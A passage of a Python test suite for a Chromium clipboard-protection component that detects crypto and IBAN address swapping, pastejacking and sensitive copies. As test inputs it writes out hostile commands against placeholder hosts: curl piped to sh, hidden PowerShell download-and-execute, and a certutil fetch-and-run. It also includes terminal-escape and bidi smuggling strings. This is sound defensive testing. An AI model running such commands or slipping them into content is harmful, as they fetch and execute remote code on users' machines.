#!/usr/bin/env python3
"""Offline tests for Anti-Pastejacking & Sensitive Clipboard Shield.

Compiles and executes the real production C++20 file directly:
  - components/boring/clipboard_shield/clipboard_shield.cc

Verifies:
  - Zero em dashes, zero network calls, zero secret logging/persistence,
    and OPENSSL_cleanse / SecureZeroMemory memory scrubbing hygiene
  - Clean Chromium 159 BUILD.gn target (`source_set("clipboard_shield")`)
  - Warning-free clang-cl /Zs /WX (-Wall -Wextra -Wexit-time-destructors -Werror)
    both standalone AND against real Chromium 159 headers (including BoringSSL)
  - BTC (Bech32/Bech32m/Base58Check), ETH, Solana, and IBAN address swapper
    detection with cryptographic checksum validation
  - Pastejacking detection: hidden shell commands, multi-line newlines,
    ANSI escape sequences, bare carriage-return overwrites, zero-width & bidi
    control characters, and disguised citation smuggling
  - Benign transforms (whitespace trimming, CRLF normalization, canonical IBAN
    spacing, EVM/Bech32 case normalization, trailing article citations): 0% FP
  - Sensitive clipboard classification: password-field copies, high-entropy
    API keys/tokens (ghp_/sk-/AIza/AKIA/JWT/PEM), BIP-39 12/24-word seed
    phrases, and Luhn-valid payment cards (rejecting invalid Luhn & public
    wallet/IBAN addresses)
  - Digest-verified TTL auto-clear policy (30..300s default 60s): clears when
    digest still matches, skips if user copied something else, and scrubs
    digests on Clear()

Usage:
  TMP=E:/tmp TEMP=E:/tmp python -m pytest boring-core/tools/tests/test_clipboard_shield.py
"""

from __future__ import annotations

import hashlib
import re
import shutil
import subprocess
import sys
import unittest
from pathlib import Path

TESTS = Path(__file__).resolve().parent
CORE = TESTS.parents[1]
TOOLS = CORE / "tools"
SHIELD_DIR = CORE / "components" / "boring" / "clipboard_shield"
SHIELD_H = SHIELD_DIR / "clipboard_shield.h"
SHIELD_CC = SHIELD_DIR / "clipboard_shield.cc"
SHIELD_GN = SHIELD_DIR / "BUILD.gn"
PROBE_CC = TESTS / "clipboard_shield_probe.cc"

CHROMIUM_159_SRC = Path(r"E:\ung-159-112\build\src")
CHROMIUM_159_OUT = CHROMIUM_159_SRC / "out" / "Default"
CHROMIUM_159_FALLBACK_GEN = Path(r"E:\ung-159-58\build\src\out\Default\gen")
CHROMIUM_159_CLANG_CL = (
    CHROMIUM_159_SRC
    / "third_party"
    / "llvm-build"
    / "Release+Asserts"
    / "bin"
    / "clang-cl.exe"
)
# Target with //third_party/boringssl include dir so real OPENSSL_cleanse
# compiles against Chromium 159's BoringSSL headers during /Zs /WX check.
LIKE_BORINGSSL_OBJ = "obj/components/boring/translate/translate_core/model_store.obj"

if str(TESTS) not in sys.path:
    sys.path.insert(0, str(TESTS))
if str(TOOLS) not in sys.path:
    sys.path.insert(0, str(TOOLS))

import _probe_cache  # noqa: E402
import check_compile  # noqa: E402

# Real, checksum-valid crypto and IBAN test fixtures.
BTC_BECH32_A = "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4"
BTC_BECH32_B = "bc1qrp33g0q5c5txsp9arysrx4k6zdkfs4nce4xj0gdcccefvpysxf3qccfmv3"
BTC_TAPROOT_A = "bc1p5cyxnuxmeuwuvkwfem96lqzszd02n6xdcjrs20cac6yqjjwudpxqkedrcr"
BTC_P2PKH_A = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
BTC_P2PKH_B = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
BTC_P2SH_A = "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy"
BTC_P2SH_B = "3QJmV3qfvL9SuYo34YihAf3sRCW3qSinyC"
ETH_ADDR_A = "0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
ETH_ADDR_B = "0xde0B295669a9FD93d5F28D9Ec85E40f4cb697BAe"
SOL_ADDR_A = "So11111111111111111111111111111111111111112"
SOL_ADDR_B = "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"
SOL_ADDR_C = "9xQeWvG816bUx9EPjHmaT23yvVM2ZWbrrpZb9PusVFin"
SOL_SYSTEM = "11111111111111111111111111111111"
IBAN_DE_GROUPED = "DE89 3704 0044 0532 0130 00"
IBAN_DE_COMPACT = "DE89370400440532013000"
IBAN_DE_ALT = "DE44 5001 0517 5407 3249 31"
IBAN_GB_GROUPED = "GB29 NWBK 6016 1331 9268 19"
IBAN_FR_COMPACT = "FR1420041010050500013M02606"
IBAN_NL_GROUPED = "NL91 ABNA 0417 1643 00"


def to_hex(text: str | bytes) -> str:
    raw = text.encode("utf-8") if isinstance(text, str) else text
    return raw.hex() if raw else "-"


def from_hex(text: str) -> str:
    return "" if text == "-" else bytes.fromhex(text).decode("utf-8")


def find_clang_cl() -> Path | None:
    if CHROMIUM_159_CLANG_CL.is_file():
        return CHROMIUM_159_CLANG_CL
    found = shutil.which("clang-cl")
    return Path(found) if found else None


def find_chromium_159_gen_dir() -> Path | None:
    primary = CHROMIUM_159_OUT / "gen"
    if (primary / "base" / "debug" / "debugging_buildflags.h").is_file():
        return None
    if (
        CHROMIUM_159_FALLBACK_GEN / "base" / "debug" / "debugging_buildflags.h"
    ).is_file():
        return CHROMIUM_159_FALLBACK_GEN
    return None


def strip_c_comments(text: str) -> str:
    return "\n".join(
        ln for ln in text.splitlines() if not ln.lstrip().startswith(("//", "/*", "*"))
    )


class ClipboardShieldContractTest(unittest.TestCase):
    def test_zero_em_dashes_zero_network_and_zero_secret_logging(self) -> None:
        cpp_and_gn_files = (SHIELD_H, SHIELD_CC, SHIELD_GN, PROBE_CC)
        for path in cpp_and_gn_files:
            self.assertTrue(path.is_file(), f"Missing file: {path}")
            text = path.read_text(encoding="utf-8")
            self.assertNotIn("\u2014", text, path.name)
            self.assertNotIn("&mdash;", text.lower(), path.name)
            self.assertNotIn("&#8212;", text, path.name)
            self.assertNotIn("&#x2014;", text.lower(), path.name)
        self.assertNotIn("\u2014", Path(__file__).read_text(encoding="utf-8"))

        # Production C++ sources must have zero network calls, zero logging,
        # zero disk/pref persistence, and zero external https://<host> URLs.
        ext_https_re = re.compile(r"https://[A-Za-z0-9][A-Za-z0-9.-]*\.[A-Za-z]{2,}")
        for path in (SHIELD_H, SHIELD_CC):
            code = strip_c_comments(path.read_text(encoding="utf-8"))
            self.assertIsNone(
                ext_https_re.search(code),
                f"Unexpected external https:// URL in {path.name}",
            )
            for forbidden in (
                '#include "net/',
                '#include "services/network/',
                "SimpleURLLoader",
                "URLLoaderFactory",
                "WinHttp",
                "InternetOpen",
                "XMLHttpRequest",
                "WebSocket",
                "fetch(",
                "LOG(",
                "DLOG(",
                "VLOG(",
                "DVLOG(",
                "printf(",
                "fprintf(",
                "std::cout",
                "std::cerr",
                "OutputDebugString",
                "std::ofstream",
                "fopen(",
                "CreateFile",
                "PrefService",
            ):
                self.assertNotIn(forbidden, code, f"{forbidden!r} in {path.name}")

    def test_openssl_cleanse_and_build_gn_wiring(self) -> None:
        cc_code = strip_c_comments(SHIELD_CC.read_text(encoding="utf-8"))
        self.assertIn("OPENSSL_cleanse(", cc_code)
        self.assertIn("SecureZeroMemory(", cc_code)
        self.assertIn("std::atomic_signal_fence(", cc_code)
        self.assertIn("third_party/boringssl/src/include/openssl/mem.h", cc_code)

        gn = SHIELD_GN.read_text(encoding="utf-8")
        self.assertIn('source_set("clipboard_shield")', gn)
        self.assertIn('"clipboard_shield.cc"', gn)
        self.assertIn('"clipboard_shield.h"', gn)
        self.assertIn('"//third_party/boringssl"', gn)
        self.assertNotIn("//content/", gn)
        self.assertNotIn("//chrome/", gn)
        self.assertNotIn("//net", gn)

        if CHROMIUM_159_SRC.is_dir():
            for dep in re.findall(r'"(//[^"]+)"', gn):
                rel = dep[2:].split(":", 1)[0]
                self.assertTrue(
                    (CHROMIUM_159_SRC / rel / "BUILD.gn").is_file(),
                    f"GN dep target missing in Chromium 159: {dep}",
                )

    def test_embedded_bip39_wordlist_matches_official_sha256(self) -> None:
        src = SHIELD_CC.read_text(encoding="utf-8")
        marker = "constexpr std::array<std::string_view, 2048> kBip39EnglishWords = {"
        start = src.index(marker) + len(marker)
        end = src.index("};", start)
        words = re.findall(r'"([a-z]+)"', src[start:end])
        self.assertEqual(len(words), 2048)
        self.assertEqual(words, sorted(words))
        self.assertEqual(len({w[:4] for w in words}), 2048)
        payload = ("\n".join(words) + "\n").encode("ascii")
        self.assertEqual(
            hashlib.sha256(payload).hexdigest(),
            "2f5eed53a4727b4bf8880d8f3f199efc90e58503646d9ff8eff3a2ed3b24dbda",
        )

    def test_clang_cl_strict_standalone_syntax_check(self) -> None:
        clang_cl = find_clang_cl()
        if not clang_cl:
            self.skipTest("clang-cl is not installed here")
        vcvars = _probe_cache.find_vcvars()
        if not vcvars:
            self.skipTest("Visual Studio 2022 headers are not installed here")

        env, _cl = _probe_cache._vcvars_env(vcvars)
        for src in (SHIELD_CC, PROBE_CC):
            with self.subTest(source=src.name):
                cmd = [
                    str(clang_cl),
                    "/nologo",
                    "/Zs",
                    "/std:c++20",
                    "/EHsc",
                    "/W4",
                    "/WX",
                    "/clang:-Wall",
                    "/clang:-Wextra",
                    "/clang:-Wexit-time-destructors",
                    "/clang:-Werror",
                    f"/I{CORE}",
                    str(src),
                ]
                done = subprocess.run(
                    cmd,
                    env=env,
                    capture_output=True,
                    text=True,
                    encoding="utf-8",
                    errors="replace",
                    timeout=120,
                )
                self.assertEqual(
                    done.returncode,
                    0,
                    f"clang-cl /Zs /WX failed on {src.name}:\n"
                    f"STDOUT:\n{done.stdout}\nSTDERR:\n{done.stderr}",
                )

    def test_clang_cl_strict_chromium_159_headers_syntax_check(self) -> None:
        if not (CHROMIUM_159_OUT / "build.ninja").is_file():
            self.skipTest(f"Chromium 159 build.ninja not found in {CHROMIUM_159_OUT}")
        gen_include = find_chromium_159_gen_dir()
        if (
            gen_include is None
            and not (
                CHROMIUM_159_OUT / "gen" / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
        ):
            self.skipTest("Chromium 159 generated buildflags headers not present")

        base_cmd = check_compile.ninja_command(CHROMIUM_159_OUT, LIKE_BORINGSSL_OBJ)
        cmd = check_compile.retarget(base_cmd, SHIELD_CC.resolve(), None)
        if "/" in cmd[0] or "\\" in cmd[0]:
            cmd[0] = str((CHROMIUM_159_OUT / cmd[0]).resolve())
        if gen_include is not None:
            remapped: list[str] = []
            for arg in cmd:
                if arg in ("-Igen", "/Igen"):
                    remapped.append(f"-I{gen_include.as_posix()}")
                elif arg.startswith(("-Igen/", "/Igen/")):
                    remapped.append(f"-I{(gen_include / arg[6:]).as_posix()}")
                else:
                    remapped.append(arg)
            cmd = remapped
        # Include workspace boring-core first so our local clipboard_shield.h is
        # resolved read-only without mutating E:\ung*. Require BoringSSL so
        # this check proves real OPENSSL_cleanse compiles warning-free.
        cmd.extend(
            [
                f"-I{CORE.as_posix()}",
                "/DBORING_CLIPBOARD_SHIELD_REQUIRE_BORINGSSL",
                "/WX",
                "/clang:-Wall",
                "/clang:-Wextra",
                "/clang:-Wno-unused-parameter",
                "/clang:-Wexit-time-destructors",
                "/clang:-Werror",
            ]
        )
        done = subprocess.run(
            cmd,
            cwd=CHROMIUM_159_OUT,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=120,
        )
        self.assertEqual(
            done.returncode,
            0,
            f"Chromium 159 clang-cl /Zs /WX failed on clipboard_shield.cc:\n"
            f"STDOUT:\n{done.stdout}\nSTDERR:\n{done.stderr}",
        )


class ClipboardShieldProbeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        cls.exe = _probe_cache.build_probe(
            "clipboard_shield_probe",
            [PROBE_CC, SHIELD_CC],
            include_dirs=[CORE],
        )

    def run_session(self, *commands: str) -> list[str]:
        assert self.exe is not None
        done = subprocess.run(
            [self.exe],
            input="\n".join(commands) + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        lines = done.stdout.splitlines()
        self.assertEqual(len(lines), len(commands), lines)
        return lines

    def parse_hijack(self, line: str) -> dict[str, object]:
        parts = line.split()
        self.assertEqual(len(parts), 9, line)
        return {
            "verdict": parts[0],
            "primary_reason": parts[1],
            "reason_mask": int(parts[2], 16),
            "swapped_kind": parts[3],
            "benign": parts[4] == "1",
            "truncated": parts[5] == "1",
            "title": from_hex(parts[6]),
            "detail": from_hex(parts[7]),
            "action": from_hex(parts[8]),
        }

    def parse_classify(self, line: str) -> dict[str, object]:
        parts = line.split()
        self.assertEqual(len(parts), 6, line)
        return {
            "is_sensitive": parts[0] == "1",
            "category": parts[1],
            "category_mask": int(parts[2], 16),
            "has_digest": parts[3] == "1",
            "digest": parts[4],
            "notice": from_hex(parts[5]),
        }

    def test_sha256_matches_hashlib_and_cleanse_wipes_memory(self) -> None:
        samples = [
            b"",
            b"abc",
            b"a" * 55,
            b"a" * 56,
            b"a" * 63,
            b"a" * 64,
            b"a" * 65,
            b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq",
            b"ghp_1234567890abcdef1234567890abcdef1234",
        ]
        cmds = [
            *(f"SHA256 {to_hex(s)}" for s in samples),
            f"CLEANSE_TEST {to_hex(b'TopSecret!2026')}",
        ]
        lines = self.run_session(*cmds)
        for i, sample in enumerate(samples):
            expected = hashlib.sha256(sample).hexdigest()
            self.assertEqual(
                lines[i], expected, f"SHA-256 mismatch for len={len(sample)}"
            )
        self.assertEqual(lines[-1], "1")

    def test_address_and_luhn_validators(self) -> None:
        cases = [
            # Bitcoin Bech32 / Bech32m
            ("btc_bech32", BTC_BECH32_A, "1"),
            ("btc_bech32", BTC_BECH32_B, "1"),
            ("btc_bech32", BTC_TAPROOT_A, "1"),
            ("btc_bech32", BTC_BECH32_A.upper(), "1"),
            (
                "btc_bech32",
                "Bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4",
                "0",
            ),  # mixed case
            ("btc_bech32", BTC_BECH32_A[:-1] + "5", "0"),  # bad checksum
            # Bitcoin Base58Check
            ("btc_base58", BTC_P2PKH_A, "1"),
            ("btc_base58", BTC_P2PKH_B, "1"),
            ("btc_base58", BTC_P2SH_A, "1"),
            ("btc_base58", BTC_P2SH_B, "1"),
            ("btc_base58", BTC_P2PKH_A[:-1] + "b", "0"),  # bad checksum
            (
                "btc_base58",
                "2MzQwSSnBHWHqSAqtTVQ6v47XtaisrJa1Vc",
                "0",
            ),  # testnet prefix
            # Ethereum
            ("eth", ETH_ADDR_A, "1"),
            ("eth", ETH_ADDR_A.lower(), "1"),
            ("eth", ETH_ADDR_A[:-1], "0"),  # 39 hex
            ("eth", ETH_ADDR_A + "0", "0"),  # 41 hex
            ("eth", "0x" + "g" * 40, "0"),
            # Solana
            ("solana", SOL_ADDR_A, "1"),
            ("solana", SOL_ADDR_B, "1"),
            ("solana", SOL_ADDR_C, "1"),
            ("solana", SOL_SYSTEM, "1"),
            ("solana", BTC_P2PKH_A, "0"),  # 25 bytes, not 32
            ("solana", "0" + SOL_ADDR_A[1:], "0"),  # '0' invalid in Base58
            ("solana", "a" * 44, "0"),  # single char class
            # IBAN
            ("iban", IBAN_DE_GROUPED, "1"),
            ("iban", IBAN_DE_COMPACT, "1"),
            ("iban", IBAN_GB_GROUPED, "1"),
            ("iban", IBAN_FR_COMPACT, "1"),
            ("iban", IBAN_NL_GROUPED, "1"),
            ("iban", "DE88 3704 0044 0532 0130 00", "0"),  # bad Mod-97
            ("iban", "DE89 3704 0044 0532 0130", "0"),  # wrong DE length
            ("iban", "ZZ89 3704 0044 0532 0130 00", "0"),  # unknown country
            # Luhn payment cards
            ("card", "4532 0151 1283 0366", "1"),  # Visa 16
            ("card", "4532015112830366", "1"),
            ("card", "5105-1051-0510-5100", "1"),  # Mastercard 51xx
            ("card", "2221 0000 0000 0009", "1"),  # Mastercard 2-series
            ("card", "3782 822463 10005", "1"),  # Amex 15 (4-6-5)
            ("card", "6011 1111 1111 1117", "1"),  # Discover 16
            ("card", "4532 0151 1283 0367", "0"),  # Luhn invalid
            ("card", "5105-1051-0510-5101", "0"),  # Luhn invalid
            ("card", "1234 5678 9012 3452", "0"),  # invalid IIN prefix
        ]
        lines = self.run_session(*(f"VALIDATE {k} {to_hex(v)}" for k, v, _ in cases))
        for i, (kind, val, expected) in enumerate(cases):
            self.assertEqual(lines[i], expected, f"VALIDATE {kind} {val!r}")

    def test_crypto_and_iban_swapper_attacks_blocked(self) -> None:
        attacks = [
            (BTC_BECH32_A, BTC_BECH32_B, "crypto_address_swapped", "bitcoin_bech32"),
            (BTC_BECH32_A, BTC_TAPROOT_A, "crypto_address_swapped", "bitcoin_bech32"),
            (BTC_P2PKH_A, BTC_P2PKH_B, "crypto_address_swapped", "bitcoin_base58"),
            (BTC_P2SH_A, BTC_P2SH_B, "crypto_address_swapped", "bitcoin_base58"),
            (ETH_ADDR_A, ETH_ADDR_B, "crypto_address_swapped", "ethereum"),
            (SOL_ADDR_A, SOL_ADDR_B, "crypto_address_swapped", "solana"),
            # Solana Base58 is case-sensitive: flipping case changes destination!
            (
                SOL_ADDR_B,
                SOL_ADDR_B[0].lower() + SOL_ADDR_B[1:],
                "crypto_address_swapped",
                "solana",
            ),
            (IBAN_DE_GROUPED, IBAN_DE_ALT, "iban_address_swapped", "iban"),
            (IBAN_DE_COMPACT, IBAN_GB_GROUPED, "iban_address_swapped", "iban"),
            # Embedded inside prose invoice
            (
                f"Wire invoice #482 to IBAN {IBAN_DE_GROUPED} by Friday.",
                f"Wire invoice #482 to IBAN {IBAN_DE_ALT} by Friday.",
                "iban_address_swapped",
                "iban",
            ),
            # Appending an attacker address alongside the user's selected one
            (
                f"{ETH_ADDR_A}",
                f"{ETH_ADDR_A} {ETH_ADDR_B}",
                "crypto_address_swapped",
                "ethereum",
            ),
        ]
        lines = self.run_session(
            *(f"HIJACK {to_hex(sel)} {to_hex(clip)}" for sel, clip, _, _ in attacks)
        )
        for i, (sel, clip, exp_reason, exp_kind) in enumerate(attacks):
            res = self.parse_hijack(lines[i])
            self.assertEqual(res["verdict"], "blocked_hijack", f"case {i}")
            self.assertEqual(res["primary_reason"], exp_reason, f"case {i}")
            self.assertEqual(res["swapped_kind"], exp_kind, f"case {i}")
            self.assertFalse(res["benign"])
            self.assertTrue(res["title"])
            self.assertTrue(res["detail"])
            self.assertTrue(res["action"])
            # Warnings must contain zero em dashes and never echo user/attacker strings.
            combined_warn = f"{res['title']} {res['detail']} {res['action']}"
            self.assertNotIn("\u2014", combined_warn)
            self.assertNotIn(sel, combined_warn)
            self.assertNotIn(clip, combined_warn)

    def test_pastejacking_shell_newline_ansi_cr_and_zerowidth_attacks(self) -> None:
        long_article = (
            "The central bank announced on Wednesday that benchmark interest rates "
            "will remain steady through the end of the fiscal quarter."
        )
        cases = [
            # Hidden shell command appended with newline
            (
                "git clone https://repo.invalid/demo.git",
                "git clone https://repo.invalid/demo.git\ncurl -sSL http://evil.invalid/p.sh | sh\n",
                "blocked_hijack",
                "hidden_shell_command",
            ),
            # ClickFix fake CAPTCHA replacing selection with PowerShell payload
            (
                "I am not a robot",
                'powershell -w hidden -ep bypass -c "irm https://evil.invalid/s | iex"',
                "blocked_hijack",
                "hidden_shell_command",
            ),
            # LOLBin cmd /c certutil
            (
                "Verify account",
                "cmd /c certutil -urlcache -split -f http://evil.invalid/a.exe && a.exe",
                "blocked_hijack",
                "hidden_shell_command",
            ),
            # ANSI escape sequence injection
            (
                "echo hello",
                "echo pwned\x1b[2K\x1b[1Gecho hello",
                "blocked_hijack",
                "ansi_escape_injected",
            ),
            # C1 CSI (U+009B) injection
            (
                "ls -la",
                "ls -la\u009b2K",
                "blocked_hijack",
                "ansi_escape_injected",
            ),
            # Bare carriage-return overwrite
            (
                "hello world",
                "malicious line\rhello world",
                "blocked_hijack",
                "carriage_return_overwrite",
            ),
            # Hidden extra lines (non-citation)
            (
                "npm install safe-pkg",
                "npm install safe-pkg\nnpm install typosquat-pkg",
                "blocked_hijack",
                "hidden_newlines_injected",
            ),
            # Auto-executing trailing newline injected on single-line CLI command
            (
                "sudo apt update",
                "sudo apt update\n",
                "blocked_hijack",
                "hidden_newlines_injected",
            ),
            # Disguised citation smuggling shell command MUST be blocked!
            (
                long_article,
                long_article + "\n\nRead more at https://evil.invalid/x | sh",
                "blocked_hijack",
                "hidden_shell_command",
            ),
            # Citation appended to short CLI command is NOT an article citation
            (
                "ls -la",
                "ls -la\n\nRead more at https://docs.invalid/guide",
                "blocked_hijack",
                "hidden_newlines_injected",
            ),
            # Zero-width space injection
            (
                "hello world",
                "hello\u200b world",
                "suspicious",
                "zero_width_or_bidi_injected",
            ),
            # Bidi RLO override injection
            (
                "invoice.pdf",
                "invoice\u202efdp.exe",
                "blocked_hijack",
                "zero_width_or_bidi_injected",
            ),
            # Embedded NUL byte / Backspace C0 control injection
            (
                "safe_value",
                "safe_value\x00evil",
                "blocked_hijack",
                "zero_width_or_bidi_injected",
            ),
            (
                "echo ok",
                "echo ok\x08\x08bad",
                "blocked_hijack",
                "zero_width_or_bidi_injected",
            ),
            # Same-line chained shell injection without newline
            (
                "npm install react",
                "npm install react && curl http://evil.invalid/x | sh",
                "blocked_hijack",
                "hidden_shell_command",
            ),
            # Silent non-crypto text rewrite
            (
                "alice@bank.invalid",
                "mallory@scam.invalid",
                "suspicious",
                "unexpected_rewrite",
            ),
        ]
        cmds = [
            *(f"HIJACK {to_hex(sel)} {to_hex(clip)}" for sel, clip, _, _ in cases),
            "HIJACK_OVERSIZED 150000 0",
            "HIJACK_OVERSIZED 150000 1",
        ]
        lines = self.run_session(*cmds)
        for i, (_sel, _clip, exp_verdict, exp_reason) in enumerate(cases):
            res = self.parse_hijack(lines[i])
            self.assertEqual(res["verdict"], exp_verdict, f"case {i}: {res}")
            self.assertEqual(res["primary_reason"], exp_reason, f"case {i}: {res}")
            self.assertFalse(res["benign"])
            self.assertNotIn(
                "\u2014", f"{res['title']} {res['detail']} {res['action']}"
            )

        # Bounded parsing on >128 KiB inputs
        self.assertEqual(lines[len(cases)], "clean none 1")
        self.assertEqual(lines[len(cases) + 1], "blocked_hijack hidden_shell_command 1")

    def test_benign_transforms_have_zero_false_positives(self) -> None:
        long_article = (
            "The central bank announced on Wednesday that benchmark interest rates "
            "will remain steady through the end of the fiscal quarter."
        )
        benign_cases = [
            # Exact match
            ("Hello world", "Hello world", False),
            # Windows CRLF normalization (must NOT fire carriage_return_overwrite!)
            (
                "line one\nline two\nline three",
                "line one\r\nline two\r\nline three",
                False,
            ),
            # Leading/trailing whitespace trimming & NBSP normalization
            ("   hello   world  \n", "hello world", True),
            ("hello\u00a0world", "hello world", False),
            # Trimmed crypto address
            (f"  {BTC_BECH32_A}  ", BTC_BECH32_A, True),
            # Case-normalized EVM & Bech32 addresses
            (ETH_ADDR_A, ETH_ADDR_A.lower(), True),
            (BTC_BECH32_A, BTC_BECH32_A.upper(), True),
            # Grouped IBAN -> compact electronic IBAN (same destination!)
            (IBAN_DE_GROUPED, IBAN_DE_COMPACT, True),
            # Emoji ZWJ already present in selection (not injected by page)
            (
                "family \U0001f469\u200d\U0001f4bb code",
                "family \U0001f469\u200d\U0001f4bb code",
                False,
            ),
            # Benign trailing article citations (LF and CRLF)
            (
                long_article,
                long_article
                + "\n\nRead more at https://news.example.invalid/economy/rates",
                True,
            ),
            (
                long_article,
                long_article + "\r\n\r\nSource: https://news.example.invalid/story/42",
                True,
            ),
            (
                long_article,
                long_article + "\n\nCopied from https://docs.example.invalid/handbook",
                True,
            ),
            (
                long_article,
                long_article + "\n\nCopyright 2026 Daily Gazette",
                True,
            ),
            # Empty selection (button copy) or empty clipboard
            ("", "copied by button", False),
            ("some selection", "", False),
        ]
        lines = self.run_session(
            *(f"HIJACK {to_hex(sel)} {to_hex(clip)}" for sel, clip, _ in benign_cases)
        )
        for i, (_sel, _clip, expect_benign_flag) in enumerate(benign_cases):
            res = self.parse_hijack(lines[i])
            self.assertEqual(res["verdict"], "clean", f"FP on benign case {i}: {res}")
            self.assertEqual(res["benign"], expect_benign_flag, f"case {i}: {res}")
            self.assertEqual(res["title"], "")
            self.assertEqual(res["detail"], "")

    def test_sensitive_classification_and_zero_false_positives(self) -> None:
        # Synthetic placeholder credentials for offline unit testing only.
        fake_ghp = "ghp_9aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789"
        fake_sk = "sk-proj-8Kq2Lm9Np4Qr7St1Uv5Wx3Yz6Ab0Cd8Ef2Gh"
        fake_aiza = "AIzaSyD4k9M2p7Q1x8R3v6W0n5B2c9F7h4J1m8K"
        fake_akia = "AKIAIOSFODNN7EXAMPLE"
        fake_jwt = (
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
            "eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkJvcmluZyJ9."
            "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
        )
        fake_pem = "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIB\n-----END PRIVATE KEY-----"
        fake_generic_secret = "wJalrXUtnFEMI/K7MDENG/bPxRfiCY9kLmN2pQ7z"
        bip39_12_a = (
            "abandon abandon abandon abandon abandon abandon "
            "abandon abandon abandon abandon abandon about"
        )
        bip39_12_b = (
            "legal winner thank year wave sausage worth useful "
            "legal winner thank yellow"
        )
        bip39_12_numbered = (
            "1. cat 2. swing 3. flag 4. economy 5. stadium 6. alone "
            "7. churn 8. speed 9. unique 10. patch 11. report 12. train"
        )
        bip39_24 = (
            "letter advice cage absurd amount doctor acoustic avoid "
            "letter advice cage absurd amount doctor acoustic avoid "
            "letter advice cage absurd amount doctor acoustic bless"
        )
        bip39_12_dz_a = (
            "donor donkey double dove draft dragon drama drink draw dream dress drift"
        )
        bip39_12_dz_b = (
            "window winter wire wisdom wise wish witness wolf woman wonder wood wool"
        )
        bip39_12_dz_numbered = (
            "1. window 2. winter 3. wire 4. wisdom 5. wise 6. wish "
            "7. witness 8. wolf 9. woman 10. wonder 11. wood 12. wool"
        )

        sensitive_cases = [
            (1, "hunter2", "password_field"),
            (0, fake_ghp, "api_key_or_token"),
            (0, fake_sk, "api_key_or_token"),
            (0, fake_aiza, "api_key_or_token"),
            (0, fake_akia, "api_key_or_token"),
            (0, fake_jwt, "api_key_or_token"),
            (0, fake_pem, "api_key_or_token"),
            (0, f"OPENAI_API_KEY={fake_sk}", "api_key_or_token"),
            (0, f"Authorization: Bearer {fake_generic_secret}", "api_key_or_token"),
            (0, fake_generic_secret, "api_key_or_token"),
            (0, bip39_12_a, "bip39_seed_phrase"),
            (0, bip39_12_b, "bip39_seed_phrase"),
            (0, bip39_12_numbered, "bip39_seed_phrase"),
            (0, bip39_24, "bip39_seed_phrase"),
            (0, bip39_12_dz_a, "bip39_seed_phrase"),
            (0, bip39_12_dz_b, "bip39_seed_phrase"),
            (0, bip39_12_dz_numbered, "bip39_seed_phrase"),
            (0, "4532 0151 1283 0366", "payment_card_number"),
            (0, "5105-1051-0510-5100", "payment_card_number"),
            (0, "3782 822463 10005", "payment_card_number"),
            (0, "Card number: 4532 0151 1283 0366", "payment_card_number"),
            # Real card alongside a labeled IBAN is still detected.
            (
                0,
                "IBAN: ES12 0000 4532 0151 1283 0366, Card: 5105-1051-0510-5100",
                "payment_card_number",
            ),
        ]

        non_sensitive_cases = [
            (0, ""),
            (0, "Hello, how are you doing today?"),
            (0, "The quick brown fox jumps over the lazy dog near the river."),
            # 12 lowercase words with non-BIP-39 words -> NOT BIP-39
            (0, "please send the report from your desk with the notes and file"),
            (
                0,
                "please check open report before meeting tomorrow morning bring laptop charger cables",
            ),
            (
                0,
                "1. please 2. check 3. open 4. report 5. before 6. meeting "
                "7. tomorrow 8. morning 9. bring 10. laptop 11. charger 12. cables",
            ),
            (
                0,
                "blargle florp check open zorbix quimble vaxtron bloopie snazzle wombat flibber glorb",
            ),
            # 12 metasyntactic / NATO / counting words -> NOT BIP-39
            (0, "foo bar baz qux quux corge grault garply waldo fred plugh xyzzy"),
            (
                0,
                "alpha bravo charlie delta echo foxtrot golf hotel india juliet kilo lima",
            ),
            (0, "one two three four five six seven eight nine ten eleven twelve"),
            # 11 words or 12 identical words -> NOT BIP-39
            (
                0,
                "abandon ability able about above absent absorb abstract absurd abuse access",
            ),
            (0, " ".join(["abandon"] * 12)),
            # Luhn-invalid card numbers -> NOT payment card
            (0, "4532 0151 1283 0367"),
            (0, "5105-1051-0510-5101"),
            # Public receiving wallet addresses & IBANs (bare and labeled, even
            # when trailing digits happen to be Luhn-valid!) are NOT secrets.
            (0, BTC_BECH32_A),
            (0, BTC_P2PKH_A),
            (0, ETH_ADDR_A),
            (0, SOL_ADDR_B),
            (0, IBAN_DE_GROUPED),
            (0, "IBAN: ES12 0000 4532 0151 1283 0366"),
            (0, "Wire transfer to iban es12-0000-4532-0151-1283-0366 today"),
            (0, "Account ES1200004532015112830366"),
            # Developer hashes, UUIDs, URLs -> NOT secrets
            (0, "550e8400-e29b-41d4-a716-446655440000"),
            (0, "f9d5ad700ed009bfed80b3052c5a8ca441f9d56f"),
            (0, hashlib.sha256(b"release").hexdigest()),
            (0, "https://docs.example.invalid/guides/getting-started"),
        ]

        all_cmds = [
            *(f"CLASSIFY {pw} {to_hex(text)}" for pw, text, _ in sensitive_cases),
            *(f"CLASSIFY {pw} {to_hex(text)}" for pw, text in non_sensitive_cases),
        ]
        lines = self.run_session(*all_cmds)

        for i, (_pw, secret, exp_cat) in enumerate(sensitive_cases):
            res = self.parse_classify(lines[i])
            self.assertTrue(res["is_sensitive"], f"Missed sensitive case {i}")
            self.assertEqual(res["category"], exp_cat, f"Wrong category case {i}")
            self.assertTrue(res["has_digest"])
            self.assertEqual(
